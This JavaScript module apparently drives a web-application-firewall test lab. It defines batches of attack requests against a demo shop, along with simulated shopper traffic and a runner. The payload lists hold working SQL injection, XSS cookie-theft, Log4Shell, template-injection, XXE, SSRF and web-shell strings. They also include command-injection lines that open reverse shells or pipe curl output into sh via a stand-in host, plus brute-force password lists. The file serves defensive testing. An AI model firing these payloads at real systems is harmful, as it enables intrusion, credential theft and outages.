// Attack catalogue for the attack lab. Each attack is a list of real HTTP
// requests against the NovaGear shop, modelled on the tool named in `tool`
// and on payloads from PayloadsAllTheThings / SecLists. The console and
// scripts/run-attack.mjs both send them with runPlan().
//
// A browser has one IP and cannot set User-Agent, so each request names the
// source address it represents (RFC 5737 / RFC 2544 ranges only) and its
// tool's user agent in X-Sim-* headers; the edge honours them only with the
// run token it issued. X-Sim-Attack labels which attack a request belongs to
// for the results table; neither the engine nor the brain ever sees it.

const PATT = 'https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/';
const TOOL = { accept: '*/*', 'accept-language': 'en', 'cache-control': 'no-cache' };
const BOT = { accept: 'application/json', 'accept-language': 'en-US,en;q=0.5', 'x-requested-with': 'XMLHttpRequest', 'content-type': 'application/json' };
const BROWSER = { accept: 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8', 'accept-language': 'en-GB,en;q=0.9' };
const BROWSER_API = { accept: 'application/json, text/plain, */*', 'accept-language': 'en-GB,en;q=0.9', 'content-type': 'application/json' };
const FORM = { ...TOOL, 'content-type': 'application/x-www-form-urlencoded' };
const UA = {
  nikto: 'Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000562)', sqlmap: 'sqlmap/1.8.2#stable (https://sqlmap.org)',
  dalfox: 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36 Dalfox',
  commix: 'commix/v4.0-stable (https://commixproject.com)', curl: 'curl/8.5.0', python: 'python-requests/2.31.0',
  hydra: 'Mozilla/4.0 (Hydra)', go: 'Go-http-client/1.1', scrapy: 'Scrapy/2.11.0 (+https://scrapy.org)',
  firefox: 'Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0',
  chrome: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
  safari: 'Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1',
};
const q = encodeURIComponent;
const every = (list, start, gap, f) => list.map((x, i) => ({ at: start + i * gap, ...f(x, i) }));

export const ATTACKS = [
  {
    id: 'recon', name: 'Reconnaissance scan', tool: 'Nikto / dirsearch', group: 'Recon', owasp: 'A05 Misconfiguration', attack: 'T1595.003', oat: '',
    target: 'GET /<common secret paths>', src: '203.0.113.20',
    desc: 'Probes for exposed configuration, backups, VCS folders and admin panels.',
    expect: 'Scanner user agent blocked by rule 9011; the brain watchlists the source.',
    ref: 'https://github.com/danielmiessler/SecLists/tree/master/Discovery/Web-Content',
    gen: () => every(['/.env', '/.git/config', '/.git/HEAD', '/wp-admin/', '/wp-login.php', '/phpmyadmin/', '/backup.zip', '/backup.sql', '/db.sql', '/admin.php', '/config.php.bak',
      '/.htaccess', '/server-status', '/actuator/env', '/.DS_Store', '/id_rsa', '/.svn/entries', '/.aws/credentials', '/web.config', '/info.php', '/phpinfo.php', '/debug', '/console', '/admin/', '/old/', '/test/', '/api/v1/users', '/robots.txt'],
    0, 300, p => ({ src: '203.0.113.20', ua: UA.nikto, headers: TOOL, method: 'GET', path: p })),
  },
  {
    id: 'sqli', name: 'SQL injection', tool: 'sqlmap', group: 'Injection', owasp: 'A03 Injection', attack: 'T1190', oat: '',
    target: 'GET /api/products?id=', src: '203.0.113.21',
    desc: 'Boolean, UNION, error-based and time-based payloads against the product id parameter, which the shop concatenates into SQL.',
    expect: 'SQL tokenizer rules 1xxx block inline; the brain blocks the source after a few attempts.',
    ref: PATT + 'SQL%20Injection',
    gen: () => every(["1'", "1 AND 1=1", "1' AND '1'='1", "1' OR '1'='1", "1 OR 1=1-- -", "1' ORDER BY 5-- -", "1 UNION SELECT NULL,NULL,NULL-- -",
      "1' UNION SELECT username,password,3 FROM users-- -", "-1 UNION ALL SELECT table_name,2,3 FROM information_schema.tables-- -", "1 AND SLEEP(5)", "1' AND SLEEP(5)-- -",
      "1;SELECT pg_sleep(5)--", "1 AND (SELECT 1 FROM (SELECT(SLEEP(5)))a)", "1' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))-- -", "1 AND 1=CONVERT(int,@@version)--",
      "1') OR ('1'='1", "1' WAITFOR DELAY '0:0:5'--", "1/**/UNION/**/SELECT/**/1,2,3", "1%27%20OR%20%271%27%3D%271", "1 oR 1=1", "1' || '1'='1"],
    0, 450, p => ({ src: '203.0.113.21', ua: UA.sqlmap, headers: TOOL, method: 'GET', path: '/api/products?id=' + q(p) })),
  },
  {
    id: 'xss', name: 'Reflected XSS', tool: 'Dalfox / XSStrike', group: 'Injection', owasp: 'A03 Injection', attack: 'T1189', oat: '',
    target: 'GET /search?q=', src: '203.0.113.22',
    desc: 'Script, event-handler, SVG, javascript: URI and encoded variants in the search box, echoed into the results page.',
    expect: 'XSS analyser 2xxx blocks inline; repeated attempts get the source blocked.',
    ref: PATT + 'XSS%20Injection',
    gen: () => every(['<script>alert(1)</script>', '<script>prompt(1)</script>', '<script>confirm(1)</script>', '<img src=x onerror=alert(1)>', '<svg onload=alert(1)>', '<svg/onload=confirm`1`>',
      '"><script>fetch("//203.0.113.9/"+document.cookie)</script>', "'><img src=x onerror=prompt(document.domain)>", '<iframe src=javascript:alert(1)>', '<body onload=alert(1)>',
      '<details open ontoggle=alert(1)>', '<a href="javascript:alert(1)">x</a>', '%3Cscript%3Ealert(1)%3C%2Fscript%3E', '<ScRiPt>alert(1)</sCrIpT>', '<img src=x onerror=&#97;lert(1)>'],
    0, 450, p => ({ src: '203.0.113.22', ua: UA.dalfox, headers: TOOL, method: 'GET', path: '/search?q=' + q(p) })),
  },
  {
    id: 'xss-stored', name: 'Stored XSS', tool: 'Burp Suite (manual)', group: 'Injection', owasp: 'A03 Injection', attack: 'T1189', oat: '',
    target: 'POST /product/3/review', src: '203.0.113.23',
    desc: 'Scripts posted as product reviews, which every later visitor would load.',
    expect: 'Blocked inline in the form body; nothing is saved.',
    ref: PATT + 'XSS%20Injection',
    gen: () => every(['<script>new Image().src="//203.0.113.9/c?"+document.cookie</script>', '<img src=x onerror=alert(document.cookie)>', 'Great boots! <svg onload=alert(1)>', '<a href=javascript:alert(1)>see photos</a>', '<iframe src=//203.0.113.9/phish></iframe>', 'Nice<script>alert(1)</script>'],
    0, 900, p => ({ src: '203.0.113.23', ua: UA.firefox, headers: FORM, method: 'POST', path: '/product/3/review', body: `name=Jo&text=${q(p)}` })),
  },
  {
    id: 'cmdi', name: 'OS command injection', tool: 'commix', group: 'Injection', owasp: 'A03 Injection', attack: 'T1059.004', oat: '',
    target: 'GET /api/ping?host=', src: '203.0.113.24',
    desc: 'Shell separators and substitutions appended to the host the status page pings.',
    expect: 'Command-injection analyser 3xxx blocks inline; source blocked.',
    ref: PATT + 'Command%20Injection',
    gen: () => every(['127.0.0.1;id', '127.0.0.1|id', '127.0.0.1&&whoami', '127.0.0.1;cat /etc/passwd', '$(id)', '`id`', '127.0.0.1;uname -a', '127.0.0.1|nc 203.0.113.9 4444 -e /bin/sh',
      '127.0.0.1;curl 203.0.113.9/x.sh|sh', '127.0.0.1%0aid', '127.0.0.1;bash -i >& /dev/tcp/203.0.113.9/4444 0>&1', ';ls${IFS}-la'],
    0, 500, p => ({ src: '203.0.113.24', ua: UA.commix, headers: TOOL, method: 'GET', path: '/api/ping?host=' + q(p) })),
  },
  {
    id: 'traversal', name: 'Path traversal / LFI', tool: 'dotdotpwn', group: 'Injection', owasp: 'A01 Broken Access Control', attack: 'T1083', oat: '',
    target: 'GET /download?file=', src: '203.0.113.25',
    desc: 'Dot-dot sequences, encodings and absolute paths in the invoice download parameter.',
    expect: 'Traversal analyser 4xxx blocks inline after decoding; source blocked.',
    ref: PATT + 'Directory%20Traversal',
    gen: () => every(['../../../../etc/passwd', '..%2f..%2f..%2fetc%2fpasswd', '%2e%2e%2f%2e%2e%2fetc%2fpasswd', '....//....//etc/passwd', '..\\..\\windows\\win.ini', '/etc/shadow',
      '..%252f..%252fetc%252fpasswd', '%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd', '../../../../proc/self/environ', 'invoice-1.pdf/../../../../etc/hosts', '..%5c..%5cboot.ini', '/var/www/../../etc/passwd'],
    0, 500, p => ({ src: '203.0.113.25', ua: UA.go, headers: TOOL, method: 'GET', path: '/download?file=' + (p.includes('%') ? p : q(p)) })),
  },
  {
    id: 'ssrf', name: 'Server-side request forgery', tool: 'SSRFmap', group: 'Injection', owasp: 'A10 SSRF', attack: 'T1190', oat: '',
    target: 'GET /api/stock?url=', src: '203.0.113.26',
    desc: 'Makes the stock checker fetch cloud metadata, localhost and non-HTTP schemes.',
    expect: 'SSRF rules 9007/9008 block inline.',
    ref: PATT + 'Server%20Side%20Request%20Forgery',
    gen: () => every(['http://169.254.169.254/latest/meta-data/iam/security-credentials/', 'http://metadata.google.internal/computeMetadata/v1/', 'http://127.0.0.1:8080/admin', 'http://localhost/server-status',
      'file:///etc/passwd', 'gopher://127.0.0.1:6379/_INFO', 'http://[::1]/', 'http://2130706433/', 'http://169.254.169.254.nip.io/', 'dict://127.0.0.1:11211/stat'],
    0, 600, p => ({ src: '203.0.113.26', ua: UA.python, headers: TOOL, method: 'GET', path: '/api/stock?url=' + q(p) })),
  },
  {
    id: 'log4shell', name: 'Log4Shell (CVE-2021-44228)', tool: 'log4j-scan', group: 'Known CVE', owasp: 'A06 Vulnerable Components', attack: 'T1190', oat: '',
    target: 'any request, payload in headers', src: '203.0.113.27',
    desc: 'JNDI lookups, including obfuscated forms, in User-Agent, Referer and X-Api-Version, which the shop\'s Java logger would resolve.',
    expect: 'Rule 9001 blocks inline. Cloudflare\'s managed rules may stop some first; those are counted separately.',
    ref: 'https://github.com/fullhunt/log4j-scan',
    gen: () => every(['${jndi:ldap://203.0.113.9:1389/a}', '${${lower:j}ndi:${lower:l}dap://203.0.113.9/a}', '${${::-j}${::-n}${::-d}${::-i}:rmi://203.0.113.9/a}', '${jndi:dns://203.0.113.9/a}',
      '${${env:BARFOO:-j}ndi${env:BARFOO:-:}ldap://203.0.113.9/a}', '${jndi:${lower:l}${lower:d}a${lower:p}://203.0.113.9/a}'],
    0, 700, (p, i) => ({ src: '203.0.113.27', ua: i % 2 ? UA.curl : p, headers: i % 2 ? { ...TOOL, 'x-api-version': p, referer: p } : TOOL, method: 'GET', path: i % 3 === 2 ? '/search?q=' + q(p) : '/' })),
  },
  {
    id: 'ssti', name: 'Template injection (SSTI)', tool: 'tplmap', group: 'Injection', owasp: 'A03 Injection', attack: 'T1190', oat: '',
    target: 'GET /preview?tpl=', src: '203.0.113.28',
    desc: 'Arithmetic probes and object-traversal payloads for Jinja2, Twig, Freemarker and EL in the e-mail template preview.',
    expect: 'SSTI rules 9002/9003/9019 block inline.',
    ref: PATT + 'Server%20Side%20Template%20Injection',
    gen: () => every(['{{7*7}}', '${7*7}', '<%= 7*7 %>', '#{7*7}', "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}", "{{''.__class__.__mro__[1].__subclasses__()}}",
      '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}', '{{self._TemplateReference__context.cycler.__init__.__globals__.os.popen("id").read()}}', '${T(java.lang.Runtime).getRuntime().exec("id")}'],
    0, 600, p => ({ src: '203.0.113.28', ua: UA.python, headers: TOOL, method: 'GET', path: '/preview?tpl=' + q(p) })),
  },
  {
    id: 'xxe', name: 'XML external entity (XXE)', tool: 'Burp Suite', group: 'Injection', owasp: 'A05 Misconfiguration', attack: 'T1190', oat: '',
    target: 'POST /api/import (XML)', src: '203.0.113.29',
    desc: 'DOCTYPE declarations with SYSTEM entities in the bulk product import.',
    expect: 'XXE rule 9006 blocks inline.',
    ref: PATT + 'XXE%20Injection',
    gen: () => every(['<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><products><product>&x;</product></products>',
      '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % d SYSTEM "http://203.0.113.9/evil.dtd">%d;]><products/>',
      '<!DOCTYPE r [<!ENTITY x SYSTEM "http://169.254.169.254/latest/meta-data/">]><products><product>&x;</product></products>',
      '<?xml version="1.0" encoding="UTF-16"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///c:/windows/win.ini">]><products>&x;</products>'],
    0, 900, p => ({ src: '203.0.113.29', ua: UA.curl, headers: { ...TOOL, 'content-type': 'application/xml' }, method: 'POST', path: '/api/import', body: p })),
  },
  {
    id: 'nosqli', name: 'NoSQL injection', tool: 'NoSQLMap', group: 'Injection', owasp: 'A03 Injection', attack: 'T1190', oat: '',
    target: 'POST /api/users/lookup, POST /login (JSON)', src: '203.0.113.30',
    desc: 'MongoDB operator objects ($ne, $gt, $regex, $where) instead of plain strings.',
    expect: 'NoSQL rules 9009/9010 block inline.',
    ref: PATT + 'NoSQL%20Injection',
    gen: () => every([['/api/users/lookup', '{"email":{"$ne":null}}'], ['/api/users/lookup', '{"email":{"$gt":""}}'], ['/login', '{"email":"admin@novagear.shop","password":{"$ne":"x"}}'],
      ['/login', '{"email":{"$regex":"^adm"},"password":{"$gt":""}}'], ['/api/users/lookup', '{"$where":"sleep(5000)"}'], ['/api/users/lookup', '{"email":{"$in":["admin@novagear.shop"]}}']],
    0, 700, ([path, body]) => ({ src: '203.0.113.30', ua: UA.python, headers: { ...TOOL, 'content-type': 'application/json' }, method: 'POST', path, body })),
  },
  {
    id: 'upload', name: 'Web shell upload', tool: 'Weevely / manual', group: 'Injection', owasp: 'A04 Insecure Design', attack: 'T1505.003', oat: '',
    target: 'POST /upload (multipart)', src: '203.0.113.31',
    desc: 'PHP and JSP web shells disguised as avatar images, with double extensions and content-type spoofing.',
    expect: 'Upload rule 9017 and code-injection rules block inline.',
    ref: PATT + 'Upload%20Insecure%20Files',
    gen: () => every([['shell.php', 'image/png', "<?php echo md5('probe'); ?>"], ['avatar.php.png', 'image/png', "<?php echo md5('probe'); ?>"], ['cmd.jsp', 'image/jpeg', '<%@ page import="java.io.*" %><% out.print("probe"); %>'],
      ['shell.phtml', 'image/gif', "GIF89a<?php echo md5('probe'); ?>"], ['x.aspx', 'image/png', '<%@ Page Language="C#" %><% Response.Write("probe"); %>']],
    0, 900, ([name, ct, content]) => ({ src: '203.0.113.31', ua: UA.firefox, headers: { ...TOOL, 'content-type': 'multipart/form-data; boundary=----sentinel' }, method: 'POST', path: '/upload',
      body: `------sentinel\r\nContent-Disposition: form-data; name="avatar"; filename="${name}"\r\nContent-Type: ${ct}\r\n\r\n${content}\r\n------sentinel--\r\n` })),
  },
  {
    id: 'redirect', name: 'Open redirect', tool: 'OpenRedireX', group: 'Injection', owasp: 'A01 Broken Access Control', attack: 'T1566.002', oat: '',
    target: 'GET /go?url=', src: '203.0.113.32',
    desc: 'Redirects to attacker domains used to make phishing links look like NovaGear links.',
    expect: 'No signature can tell an external URL from a normal one, so the first request gets through. The off-site redirect it causes makes the brain patch ?url to a same-site path, which refuses every later attempt from any source.',
    ref: PATT + 'Open%20Redirect',
    gen: () => every(['https://evil.example/login', '//evil.example', 'https://novagear.shop.evil.example', '/\\evil.example', 'https:evil.example'], 0, 800,
      p => ({ src: '203.0.113.32', ua: UA.curl, headers: TOOL, method: 'GET', path: '/go?url=' + q(p) })),
  },
  {
    id: 'bruteforce', name: 'Password brute force', tool: 'Hydra', group: 'Account attacks', owasp: 'A07 Auth Failures', attack: 'T1110.001', oat: 'OAT-007',
    target: 'POST /login, one account', src: '203.0.113.33',
    desc: 'Common passwords against admin@novagear.shop from one address. The real password is attempt 45 of 60, so an unprotected shop is taken over.',
    expect: 'No request is malicious on its own. The brain protects the account and blocks the source after about 10 failures, so attempt 45 never arrives.',
    ref: 'https://github.com/danielmiessler/SecLists/tree/master/Passwords',
    gen: () => {
      const pw = ['123456', 'password', 'admin', 'admin123', 'qwerty', 'letmein', 'welcome', 'Password1', 'Summer2024!', 'Winter2025!', 'novagear', 'NovaGear1', 'changeme', 'iloveyou', 'dragon',
        'monkey', 'football', 'baseball', 'abc123', 'trustno1', 'sunshine', 'master', 'shadow', 'superman', 'michael', 'Passw0rd', 'P@ssw0rd', 'Admin@123', 'root', 'toor', 'test', 'guest',
        'secret', 'hunter2', '1q2w3e4r', 'zaq12wsx', 'Spring2026!', 'Autumn2025!', 'Novagear2026', 'Winter2024!', 'Winter2025', 'winter2026', 'Winter2026', 'WINTER2026!', 'Winter2026!',
        'qazwsx', 'starwars', 'whatever', 'princess', 'login', 'access', 'flower', 'hello', 'charlie', 'donald', 'freedom', 'ninja', 'mustang', 'jordan23', 'batman'];
      return every(pw, 0, 330, p => ({ src: '203.0.113.33', ua: UA.hydra, headers: FORM, method: 'POST', path: '/login', body: `email=${q('admin@novagear.shop')}&password=${q(p)}` }));
    },
  },
  {
    id: 'stuffing', name: 'Credential stuffing', tool: 'OpenBullet / Sentry MBA', group: 'Account attacks', owasp: 'A07 Auth Failures', attack: 'T1110.004', oat: 'OAT-008',
    target: 'POST /login, many accounts', src: '198.51.100.0/24 + 4 others',
    desc: 'Leaked email:password pairs from 32 addresses with one bot fingerprint.',
    expect: 'The brain challenges the bot fingerprint and asks a human to approve a /24 block.',
    ref: 'https://owasp.org/www-project-automated-threats-to-web-applications/assets/oats/EN/OAT-008_Credential_Stuffing',
    gen: () => {
      const emails = ['alex@novagear.shop', 'sam@novagear.shop', 'kim@novagear.shop', 'jordan.p@mail.com', 'taylor88@mail.com', 'chris.r@mail.com', 'pat.l@mail.com'];
      const pws = ['123456', 'password1', 'qwerty123', 'iloveyou', 'Summer2024!', 'letmein', 'welcome1', 'Passw0rd', 'dragon', 'monkey123'];
      const bots = [...Array.from({ length: 28 }, (_, i) => `198.51.100.${20 + i * 7}`), '203.0.113.201', '203.0.113.202', '192.0.2.88', '192.0.2.91'];
      return Array.from({ length: 120 }, (_, i) => ({ at: i * 160, src: bots[i % bots.length], ua: UA.python, headers: BOT, method: 'POST', path: '/login', body: JSON.stringify({ email: emails[i % emails.length], password: pws[Math.floor(i / emails.length) % pws.length] }) }));
    },
  },
  {
    id: 'flood', name: 'HTTP flood (L7 DoS)', tool: 'LOIC / wrk', group: 'Availability', owasp: '—', attack: 'T1499.002', oat: 'OAT-015',
    target: 'GET /search (expensive query)', src: '203.0.113.34',
    desc: 'About 25 requests a second from one address against the search page, which hits the database on every call.',
    expect: 'The brain rate-limits the source at about 40 requests in 10 s, then blocks it.',
    ref: 'https://owasp.org/www-project-automated-threats-to-web-applications/assets/oats/EN/OAT-015_Denial_of_Service',
    gen: () => Array.from({ length: 160 }, (_, i) => ({ at: i * 40, src: '203.0.113.34', ua: UA.go, headers: TOOL, method: 'GET', path: '/search?q=' + q(['jacket', 'tent', 'boots', 'pack'][i % 4] + ' ' + i) })),
  },
  {
    id: 'ddos', name: 'Distributed flood (botnet)', tool: 'Mirai-style botnet', group: 'Availability', owasp: '—', attack: 'T1499.002', oat: 'OAT-015',
    target: 'GET /', src: '24 addresses in 198.51.100.0/24',
    desc: 'Many addresses, each fast, all with the same client fingerprint, hammering the home page.',
    expect: 'The brain challenges the shared fingerprint; real browsers are unaffected.',
    ref: 'https://www.cloudflare.com/learning/ddos/glossary/mirai-botnet/',
    gen: () => Array.from({ length: 260 }, (_, i) => ({ at: i * 35, src: `198.51.100.${150 + i % 24}`, ua: UA.go, headers: { accept: '*/*', 'accept-language': 'en-US', 'cache-control': 'max-age=0' }, method: 'GET', path: '/' })),
  },
  {
    id: 'scraping', name: 'Catalogue scraping', tool: 'Scrapy', group: 'Business logic', owasp: '—', attack: 'T1213', oat: 'OAT-011',
    target: 'GET /product/1..12, /api/products?id=1..12', src: '203.0.113.35',
    desc: 'A price-scraping bot walks every product page and API record in order, twice, in 24 seconds.',
    expect: 'The brain sees sequential item reads with no normal browsing and rate-limits the source.',
    ref: 'https://owasp.org/www-project-automated-threats-to-web-applications/assets/oats/EN/OAT-011_Scraping',
    gen: () => Array.from({ length: 48 }, (_, i) => ({ at: i * 500, src: '203.0.113.35', ua: UA.scrapy, headers: { accept: 'text/html,application/json', 'accept-language': 'en' }, method: 'GET', path: i % 2 ? `/api/products?id=${(i >> 1) % 12 + 1}` : `/product/${(i >> 1) % 12 + 1}` })),
  },
];

export const PRESETS = [
  { id: 'campaign', name: 'Full kill chain', attacks: ['recon', 'sqli', 'stuffing', 'log4shell', 'cmdi'] },
  { id: 'injection', name: 'Injection suite', attacks: ['sqli', 'xss', 'xss-stored', 'cmdi', 'traversal', 'ssrf', 'ssti', 'xxe', 'nosqli', 'upload'] },
  { id: 'accounts', name: 'Account takeover', attacks: ['bruteforce', 'stuffing'] },
  { id: 'availability', name: 'Bots & floods', attacks: ['flood', 'ddos', 'scraping'] },
];

function rng(seed) { let s = seed >>> 0; return () => { s = (Math.imul(s, 1664525) + 1013904223) >>> 0; return s / 4294967296; }; }

// Eight real shoppers, for the whole run, so false positives are measured.
// Four of them are signed in (bearer sessions) and look at their own orders
// and invoices; that benign traffic is also what the brain's positive model
// (virtual patching) and ownership check learn from.
const SESS = [
  ['nv_s_9f2c41e8a7d3b6015c4e', [1001, 1011, 1021]], ['nv_s_3b7e90d1c4a85f62e019', [1004, 1014]],
  ['nv_s_c5d81a6f2e94b07c3d18', [1007, 1017]], ['nv_s_e2a9c7d40b6f13859a7c', [1003, 1013]],
];
const VIEWS_HELP = ['about', 'shipping', 'returns', 'size-guide'];
const BACK = ['/shop/', '/shop/cart', '/shop/c/Gear', '/shop/c/Jackets', '/shop/account'];
export function userTraffic(durationMs, seed = 42) {
  const r = rng(seed);
  const out = [];
  const search = ['jacket', 'trail runner', 'backpack 40l', 'merino', 'bottle', 'poles', 'waterproof', "women's shell", 'tent 2p', 'gift card'];
  const accounts = [['alex@novagear.shop', 'correct-horse-battery'], ['sam@novagear.shop', 'blue-otter-42'], ['kim@novagear.shop', 'maple-sunrise-7']];
  for (let u = 0; u < 8; u++) {
    const src = `198.18.0.${11 + u}`, ua = [UA.chrome, UA.firefox, UA.safari][u % 3];
    const sess = SESS[u];
    const auth = sess ? { ...BROWSER_API, authorization: 'Bearer ' + sess[0] } : null;
    let t = 400 + u * 350, step = 0;
    while (t < durationMs) {
      const k = step % 12;
      const pick = xs => xs[Math.floor(r() * xs.length)];
      const add = (headers, method, path, body) => out.push({ at: t, src, ua, headers, method, path, body, user: true });
      if (k === 0) add(BROWSER, 'GET', '/');
      else if (k === 1) add(BROWSER, 'GET', '/search?q=' + q(pick(search)));
      else if (k === 2) add(BROWSER, 'GET', '/product/' + (1 + Math.floor(r() * 12)));
      else if (k === 3) add(BROWSER_API, 'GET', '/api/products?id=' + (1 + Math.floor(r() * 12)));
      else if (k === 4 && u < 3) { const [e, p] = accounts[u]; add(BROWSER_API, 'POST', '/login', JSON.stringify({ email: e, password: step === 4 && u === 0 ? p + 'x' : p })); }
      else if (k === 5 && u === 4 && step < 12) add({ ...BROWSER, 'content-type': 'application/x-www-form-urlencoded' }, 'POST', '/product/2/review', `name=Riley&text=${q("Kept me dry on a 6-hour hike. Size runs small, I'd order one up.")}`);
      else if (k === 7) add(BROWSER, 'GET', '/page?view=' + pick(VIEWS_HELP));
      else if (k === 8 && auth) add(auth, 'GET', '/api/orders');
      else if (k === 9 && auth) add(auth, 'GET', '/api/orders/' + pick(sess[1]));
      else if (k === 10) add(BROWSER, 'GET', u % 2 && sess ? '/download?file=invoice-' + pick(sess[1]) + '.pdf' : '/api/ping?host=api.novagear.shop');
      else if (k === 11) add(BROWSER, 'GET', '/go?url=' + q(pick(BACK)));
      else if (k === 6 && u === 5 && step === 18) add(BROWSER_API, 'POST', '/api/checkout/pay', JSON.stringify({ card: '4242424242424242', exp: '12/29', cvc: '123', amount: 34 }));
      else add(BROWSER, 'GET', k % 2 ? '/cart' : '/c/Gear');
      step++;
      t += 2600 + Math.floor(r() * 1800);
    }
  }
  return out;
}

// The positive model starts from a baseline of normal traffic, the way a WAF
// in learning mode has already watched the site for a while before an attack.
// It is the same shopper model with a different seed (none of it is attack
// traffic), and the console says how many requests it came from.
export function baselineTraffic(durationMs = 240_000) {
  return userTraffic(durationMs, 7).map(x => ({ p: x.path.split('?')[0], kv: paramsOf(x.path, x.body, (x.headers || {})['content-type']) })).filter(x => Object.keys(x.kv).length);
}

// Parameters of one request, as the positive model sees them: query string,
// form body and top-level JSON scalars. Secrets are never learned or kept.
const SECRET = /pass|token|secret|card|cvc|cvv|auth|session|jwt/i;
export function paramsOf(path, body, ctype = '') {
  const kv = {};
  const put = (k, v) => { if (Object.keys(kv).length < 20 && k && !SECRET.test(k) && typeof v === 'string' && v.length <= 512) kv[k.slice(0, 64)] = v; };
  const i = path.indexOf('?');
  if (i >= 0) for (const [k, v] of new URLSearchParams(path.slice(i + 1))) put(k, v);
  if (body) {
    if (/json/i.test(ctype || '')) { try { const j = JSON.parse(body); if (j && typeof j === 'object' && !Array.isArray(j)) for (const [k, v] of Object.entries(j)) put(k, typeof v === 'number' ? String(v) : v); } catch { /* not JSON */ } }
    else if (/x-www-form-urlencoded/i.test(ctype || '')) for (const [k, v] of new URLSearchParams(body)) put(k, v);
  }
  return kv;
}

// Builds the plan for the selected attacks: staggered starts, users throughout.
export function buildPlan(ids) {
  const chosen = ATTACKS.filter(a => ids.includes(a.id));
  const plan = [];
  let end = 0;
  chosen.forEach((a, i) => {
    const start = 2000 + i * 2500;
    for (const r of a.gen()) { plan.push({ ...r, at: r.at + start, attack: a.id, role: 'attacker' }); end = Math.max(end, r.at + start); }
  });
  for (const u of userTraffic(Math.max(end + 8000, 30_000))) plan.push({ ...u, attack: 'users', role: 'user' });
  return plan.sort((a, b) => a.at - b.at);
}

// Sends the plan on its schedule. onResult(item, status, verdict, ms) per response.
export async function runPlan({ base, token, plan, onResult, signal, speed = 1 }) {
  const t0 = Date.now();
  const inflight = new Set();
  for (const item of plan) {
    if (signal && signal.aborted) break;
    const wait = item.at / speed - (Date.now() - t0);
    if (wait > 0) await new Promise(res => setTimeout(res, wait));
    const headers = { ...item.headers, 'x-sim-run': token, 'x-sim-source': item.src, 'x-sim-ua': item.ua, 'x-sim-role': item.role, 'x-sim-attack': item.attack };
    if (item.method === 'GET') delete headers['content-type'];
    const sent = Date.now();
    const p = fetch(base + '/shop' + item.path, { method: item.method, headers, body: item.body, credentials: 'omit', redirect: 'manual', signal })
      .then(r => { onResult && onResult(item, r.status, r.headers.get('x-sentinel-verdict'), Date.now() - sent); return r.arrayBuffer(); })
      .catch(() => onResult && onResult(item, 0, 'error', Date.now() - sent))
      .finally(() => inflight.delete(p));
    inflight.add(p);
    if (inflight.size > 16) await Promise.race(inflight);
  }
  await Promise.all(inflight);
}
